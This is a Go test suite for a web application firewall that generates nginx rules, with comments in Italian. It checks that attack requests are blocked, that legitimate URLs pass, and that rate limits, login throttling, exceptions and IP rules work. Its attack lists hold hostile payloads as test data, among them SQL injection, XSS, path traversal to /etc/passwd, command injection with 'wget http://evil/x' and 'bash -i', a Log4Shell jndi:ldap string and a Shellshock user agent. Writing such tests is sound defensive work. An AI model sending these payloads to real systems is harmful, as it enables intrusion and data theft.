package sites

import (
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

func TestNormalNetwork(t *testing.T) {
	for text, want := range map[string]string{
		"203.0.113.7": "203.0.113.7", "203.0.113.7/24": "203.0.113.0/24", "2001:DB8::1": "2001:db8::1", "2001:db8::1/32": "2001:db8::/32",
		"::ffff:1.2.3.4": "1.2.3.4", "300.1.1.1": "", "1.2.3.4/33": "", "1.2.3": "", "a:b": "", "": "",
	} {
		if got, err := normalNetwork(text); got != want || (err == nil) != (want != "") {
			t.Errorf("%q: %q %v", text, got, err)
		}
	}
}

func TestWAFOff(t *testing.T) {
	if outside, inside := wafDefaults().conf("a.test", "/x", ""); outside+inside != "" {
		t.Errorf("unexpected configuration: %s%s", outside, inside)
	}
}

// Ogni attacco deve essere fermato dalla sua regola, o da una elencata prima.
var wafAttacks = map[string][]string{
	"files": {"/.env", "/.git/config", "/app/.env.production", "/backup.zip", "/backup-2026.tar", "/db.sql", "/dump.sql.gz", "/www.tar.gz",
		"/wp-config.php", "/wp-config.php.bak", "/wp-config.php~", "/index.php.old", "/%2eenv", "/composer.lock", "/phpinfo.php",
		"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"},
	"sqli": {"/?id=1+union+select+1,2,3", "/?id=1%20UNION%20ALL%20SELECT%20null,null", "/?id=1/**/union/**/select/**/1", "/?id=1%2520union%2520select%25201",
		"/?id=1'+or+'1'='1", "/?id=1%27%20OR%201=1--", "/?id=1%27)%20or%20(1=1", "/?id=1+and+sleep(5)", "/?id=benchmark(1000000,md5(1))",
		"/?q=select+user_pass+from+wp_users", "/?id=1;drop+table+users", "/?id=1+and+extractvalue(1,concat(0x7e,version()))", "/?t=information_schema.tables",
		"/?id=1%27;WAITFOR%20DELAY%20%270:0:5%27", "/?id=1+union(select+1)"},
	"xss": {"/?q=%3Cscript%3Ealert(1)%3C/script%3E", "/?q=%3Cimg%20src=x%20onerror=alert(1)%3E", "/?q=%253Cscript%253E", "/?q=%22%20onmouseover=%22alert(1)",
		"/?u=javascript:alert(1)", "/?q=%3Csvg/onload=alert(1)%3E", "/?q=%3Ciframe%20src=//evil%3E", "/?q=document.cookie"},
	"traversal": {"/?f=../../../../etc/passwd", "/?f=..%2f..%2f..%2fetc%2fpasswd", "/?f=%252e%252e%252f%252e%252e%252f", "/?f=/etc/passwd",
		"/?f=php://filter/convert.base64-encode/resource=index", "/?f=/proc/self/environ", "/?f=x.php%00.jpg", "/?f=..%5c..%5cwindows%5cwin.ini"},
	"code": {"/?c=;wget%20http://evil/x", "/?c=%7Cbash%20-i", "/?c=`whoami`", "/?x=$%7Bjndi:ldap://evil/a%7D", "/?a=base64_decode(x)", "/?a=system(ls)",
		"/index.php?s=/index/think/app/invokefunction&function=call_user_func_array", "/?a=%3C?php%20echo", "/cgi-bin/luci", "/?id=1%20%75%6e%69on",
		"/?-d+allow_url_include%3d1"},
	"xmlrpc": {"/xmlrpc.php"},
}

// Indirizzi normali, che non si devono mai bloccare.
var wafLegitimate = []string{
	"/", "/index.html", "/.well-known/acme-challenge/abc", "/.well-known/security.txt", "/wp-login.php", "/wp-admin/post.php?post=12&action=edit",
	"/wp-admin/load-scripts.php?c=0&load%5Bchunk_0%5D=jquery-core,jquery-migrate,utils&ver=6.8", "/wp-json/wp/v2/posts?per_page=100&_fields=id,title&orderby=date",
	"/wp-admin/admin-ajax.php?action=heartbeat", "/?s=union+square+hotel", "/?s=select+the+best+wines+from+italy", "/?s=rock+%26+roll", "/?s=l%27orologio+d%27oro",
	"/?s=O%27Reilly+and+sons", "/?s=drop+shipping+table", "/?s=javascript:+the+good+parts", "/?s=caff%C3%A8+perch%C3%A9", "/?s=document+management+system",
	"/?s=sistema+operativo+(mac)", "/?s=5%22+tablet+and+more", "/?s=sleep+better", "/?s=cat+food%3B+dog+food", "/?utm_source=x&utm_medium=email&utm_campaign=on-sale",
	"/?redirect_to=https%3A%2F%2Fexample.com%2Fwp-admin%2F&reauth=1", "/?url=https%253A%252F%252Fexample.com%252Fa%2520b", "/?onlyimages=1&one=2&online=1",
	"/it/2-home?q=Colore-Nero/Prezzo-%E2%82%AC-10-50&order=product.price.asc", "/index.php?controller=AdminProducts&token=0123456789abcdef0123456789abcdef&id_product=5&updateproduct",
	"/admin123abc/index.php/sell/catalog/products?_token=Xy-9_zA.bC~d&limit=20", "/index.php?fc=module&module=ps_facetedsearch&controller=cron&ajax=1",
	"/module/ps_shoppingcart/ajax?action=refresh&id_product=3", "/12-large_default/maglietta.jpg", "/modules/blockcart/views/js/cart.js?v=1.2.3",
	"/img/logo%20nuovo%20(1).png", "/sitemap_index.xml", "/feed/", "/blog/nmap-e-sqlmap-guida", "/blog/come-usare-union-in-sql", "/blog/information-schema",
	"/blog/javascript-onload-event", "/api/v1/items?filter%5Bname%5D=a&filter%5Btype%5D=b&sort=-created", "/api/token?x=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc-_",
	"/_next/image?url=%2Fimages%2Ffoto.jpg&w=1080&q=75", "/_next/static/chunks/pages/%5Bslug%5D-1a2b.js", "/node_modules/a.js", "/download/listino.zip", "/files/manuale.pdf",
	"/settings.php", "/configuration.php", "/database/", "/backup/", "/shop/groups?x=group", "/?q=a|b", "/?fbclid=IwAR0%2Babc%3D%3D", "/?next=/etc", "/?path=../immagini/a.jpg",
	"/?json=%7B%22a%22%3A1%2C%22b%22%3A%5B%22c%22%5D%7D", "/?filter=price%3E10%20and%20price%3C20", "/?d=2026-12-28T10%3A00%3A00%2B01%3A00", "/?callback=onclick",
}

// TestWAFNginx usa un nginx vero, da solo e senza root: NYRA_TEST_NGINX è il suo
// binario, della versione installata da Nyra.
func TestWAFNginx(t *testing.T) {
	binary := os.Getenv("NYRA_TEST_NGINX")
	if binary == "" {
		t.Skip("set NYRA_TEST_NGINX to an nginx binary")
	}
	t.Parallel()
	const address = "http://127.0.0.1:18080"
	dir := t.TempDir()
	logFile := filepath.Join(dir, "waf.log")
	conf, errors := filepath.Join(dir, "nginx.conf"), filepath.Join(dir, "error.log")
	run := func(args ...string) (string, error) {
		out, err := exec.Command(binary, append([]string{"-e", errors, "-c", conf}, args...)...).CombinedOutput()
		return string(out), err
	}
	started := false
	write := func(s wafSettings, custom string) {
		t.Helper()
		os.Remove(logFile)
		outside, inside := s.conf("a.test", logFile, custom)
		// un secondo sito controlla che i nomi non si scontrino
		outside2, inside2 := s.conf("b.test", filepath.Join(dir, "b.log"), "")
		text := fmt.Sprintf(`pid %[1]s/nginx.pid;
error_log %[1]s/error.log;
events {}
http {
    access_log off;
    client_body_temp_path %[1]s/t1; proxy_temp_path %[1]s/t2; fastcgi_temp_path %[1]s/t3; uwsgi_temp_path %[1]s/t4; scgi_temp_path %[1]s/t5;
%[2]s%[4]sserver {
    listen 127.0.0.1:18080 default_server;
%[3]s%[6]s
    root %[1]s;
    location / { try_files $uri /front; }
    location = /front { return 200 "ok $remote_addr"; }
}
server {
    listen 127.0.0.1:18080;
    server_name b.test;
%[5]s    return 200 b;
}
}
`, dir, outside, inside, outside2, inside2, custom)
		if err := os.WriteFile(conf, []byte(text), 0o644); err != nil {
			t.Fatal(err)
		}
		if out, err := run("-t"); err != nil {
			t.Fatalf("%s\n%s", out, text)
		}
		if !started {
			started = true
			if out, err := run(); err != nil {
				t.Fatal(out)
			}
			time.Sleep(400 * time.Millisecond)
		} else {
			if out, err := run("-s", "reload"); err != nil {
				t.Fatal(out)
			}
			time.Sleep(400 * time.Millisecond)
		}
	}
	t.Cleanup(func() { run("-s", "stop") })
	client := &http.Client{Timeout: 5 * time.Second, Transport: &http.Transport{DisableKeepAlives: true}}
	ask := func(method, path string, headers ...string) (int, string) {
		t.Helper()
		request, _ := http.NewRequest(method, address, nil)
		request.URL = &url.URL{Scheme: "http", Host: "127.0.0.1:18080", Opaque: path} // così com'è, senza normalizzarlo
		request.Header.Set("User-Agent", "Mozilla/5.0")
		for i := 0; i < len(headers); i += 2 {
			request.Header.Set(headers[i], headers[i+1])
		}
		response, err := client.Do(request)
		if err != nil {
			t.Fatalf("%s %s: %v", method, path, err)
		}
		defer response.Body.Close()
		body, _ := io.ReadAll(response.Body)
		return response.StatusCode, string(body)
	}
	events := func() []wafEvent {
		t.Helper()
		time.Sleep(20 * time.Millisecond) // nginx scrive dopo aver risposto
		list, err := readWAFEvents(logFile)
		if err != nil {
			t.Fatal(err)
		}
		return list
	}

	s := wafDefaults()
	s.Mode, s.RequestsPerSecond, s.LoginsPerMinute = "block", nil, nil
	all := append(slices.Clone(s.Rules), "xmlrpc")
	for rule, attacks := range wafAttacks {
		s.Rules = []string{rule} // da sola: altrimenti un'altra potrebbe coprirla
		write(s, "")
		for _, attack := range attacks {
			if status, _ := ask("GET", attack); status != 403 {
				t.Errorf("%s: %s passed (%d)", rule, attack, status)
				continue
			}
			if last := events()[0]; last.Rule != rule || !last.Blocked || last.URI != attack || last.IP != "127.0.0.1" {
				t.Errorf("%s: unexpected event %+v", attack, last)
			}
		}
	}
	s.Rules = all
	write(s, "")
	for _, path := range wafLegitimate {
		if status, _ := ask("GET", path); status != 200 {
			t.Errorf("%s was blocked: %+v", path, events()[0])
		}
	}
	// facoltativo: indirizzi di un sito vero, uno per riga
	if name := os.Getenv("NYRA_TEST_WAF_URLS"); name != "" {
		content, err := os.ReadFile(name)
		if err != nil {
			t.Fatal(err)
		}
		paths := strings.Fields(string(content))
		for _, path := range paths {
			if status, _ := ask("GET", path); status == 403 {
				last := events()[0]
				t.Logf("blocked by %s: %s", last.Rule, last.Path)
			}
		}
		t.Logf("%d real addresses", len(paths))
	}
	for _, agent := range []string{"sqlmap/1.8", "Mozilla/5.0 (compatible; Nuclei - Open-source project)", "${jndi:ldap://x}", "() { :; }; /bin/bash"} {
		if status, _ := ask("GET", "/", "User-Agent", agent); status != 403 {
			t.Errorf("%s passed", agent)
		}
	}
	for _, agent := range []string{"", "curl/8.18.0", "Googlebot/2.1 (+http://www.google.com/bot.html)", "WordPress/6.8; https://a.test", "Mozilla/5.0 (X11; Linux) Safari"} {
		if status, _ := ask("GET", "/", "User-Agent", agent); status != 200 {
			t.Errorf("%q was blocked", agent)
		}
	}
	if status, _ := ask("GET", "/"+strings.Repeat("a%20", 1500)+"?x="+strings.Repeat("'+", 800)); status != 200 {
		t.Errorf("a long request: %d", status)
	}

	// eccezioni: solo per quella regola e quel percorso
	s.Exceptions = []wafException{{"/editor.v1/*", "xss"}, {"/tutto*", ""}, {"/", "sqli"}}
	write(s, "")
	for path, want := range map[string]int{"/editor.v1/a?q=%3Cscript%3E": 200, "/editor.v1/a?q=1+union+select+1": 403, "/editorXv1/a?q=%3Cscript%3E": 403,
		"/x/editor.v1/?q=%3Cscript%3E": 403, "/tutto?q=1+union+select+1": 200, "/tutto/b?q=1+union+select+1": 200, "/?q=1+union+select+1": 200, "/b?q=1+union+select+1": 403, "/?q=%3Cscript%3E": 403, "/a?q=/tutto+union+select+1": 403, "/x/../tutto?q=%3Cscript%3E": 200} {
		if status, _ := ask("GET", path); status != want {
			t.Errorf("exceptions: %s gave %d", path, status)
		}
	}
	s.Exceptions = nil

	// indirizzi; Cloudflare vale solo per chi arriva dalle sue reti
	s.Block, s.Allow = []string{"127.0.0.0/8"}, []string{"2001:db8::/32"}
	write(s, "")
	if status, _ := ask("GET", "/"); status != 403 || events()[0].Rule != "ip" {
		t.Errorf("a blocked address got %d", status)
	}
	s.Mode = "observe"
	write(s, "")
	if status, _ := ask("GET", "/"); status != 403 {
		t.Error("a blocked address must be blocked while observing")
	}
	s.Block, s.Allow = nil, []string{"127.0.0.1"}
	s.Mode = "block"
	write(s, "")
	if status, _ := ask("GET", "/.env"); status != 200 {
		t.Error("an allowed address was blocked")
	}
	s.Allow, s.Cloudflare = nil, true
	write(s, "")
	if _, body := ask("GET", "/", "CF-Connecting-IP", "9.9.9.9"); body != "ok 127.0.0.1" {
		t.Errorf("anyone can fake the address: %s", body)
	}
	write(s, "    set_real_ip_from 127.0.0.1;\n") // come se 127.0.0.1 fosse Cloudflare
	if _, body := ask("GET", "/", "CF-Connecting-IP", "9.9.9.9"); body != "ok 9.9.9.9" {
		t.Errorf("the real address is not used: %s", body)
	}
	s.Cloudflare = false

	// osservare: niente si blocca, tutto si registra
	requests, logins := 2, 4
	s.Mode, s.RequestsPerSecond, s.LoginsPerMinute = "observe", &requests, &logins
	write(s, "")
	if ask("GET", "/pagina?q=1+union+select+1"); events()[0].Path != "/pagina" { // servita da /front
		t.Errorf("the original path is lost: %+v", events()[0])
	}
	if status, _ := ask("GET", "/.env"); status != 200 || events()[0].Rule != "files" || events()[0].Blocked {
		t.Errorf("observing: %d %+v", status, events()[0])
	}
	for range 20 {
		if status, _ := ask("GET", "/p"); status != 200 {
			t.Fatalf("observing: %d", status)
		}
	}
	if last := events()[0]; last.Rule != "rate" || last.Blocked || last.Path != "/p" {
		t.Errorf("observing: %+v", last)
	}

	// limiti: 2 al secondo con una scorta di 10, senza contare i file statici
	count := func(times int, method, path string) (ok int) {
		for range times {
			if status, _ := ask(method, path); status == 200 {
				ok++
			} else if status != 429 {
				t.Errorf("%s: %d", path, status)
			}
		}
		return ok
	}
	s.Mode = "block"
	write(s, "")
	time.Sleep(6 * time.Second) // la zona ricorda le richieste di prima
	if ok := count(40, "GET", "/p"); ok < 11 || ok > 14 {
		t.Errorf("%d requests passed", ok)
	}
	if last := events()[0]; last.Rule != "rate" || !last.Blocked {
		t.Errorf("rate: %+v", last)
	}
	if ok := count(40, "GET", "/a/b.css?v=1"); ok != 40 {
		t.Errorf("only %d static files passed", ok)
	}
	s.Exceptions = []wafException{{"/p", "rate"}}
	write(s, "")
	if ok := count(40, "GET", "/p"); ok != 40 {
		t.Errorf("the exception to the limits does not work: %d", ok)
	}
	s.RequestsPerSecond, s.Exceptions = nil, nil
	write(s, "")
	if ok := count(10, "GET", "/wp-login.php"); ok != 10 {
		t.Errorf("opening the login page is limited: %d", ok)
	}
	if ok := count(10, "POST", "/wp-login.php"); ok != 3 {
		t.Errorf("%d logins passed", ok)
	}
	for _, path := range []string{"/login", "/it/login", "/admin123/login", "/administrator/index.php", "/users/login/", "/index.php?controller=AdminLogin&token=1"} {
		if ok := count(1, "POST", path); ok != 0 {
			t.Errorf("%s is not a login page", path)
		}
	}
	if ok := count(10, "POST", "/checkout"); ok != 10 {
		t.Errorf("other forms are limited: %d", ok)
	}
	s.Exceptions = []wafException{{"/wp-login.php", "rate"}}
	write(s, "    limit_req_status 503;\n    limit_req_dry_run off;\n") // scritte a mano: non si ripetono
	if ok := count(10, "POST", "/wp-login.php"); ok != 10 {
		t.Errorf("the exception to the limits does not work: %d", ok)
	}
	if status, body := ask("GET", "/.env", "Host", "b.test"); status != 403 {
		t.Errorf("the second site: %d %s", status, body)
	}
	content, _ := os.ReadFile(errors)
	for line := range strings.Lines(string(content)) {
		if strings.Contains(line, "[warn]") && !strings.Contains(line, "limiting requests") || strings.Contains(line, "[emerg]") || strings.Contains(line, "[alert]") {
			t.Errorf("nginx: %s", line)
		}
	}
}
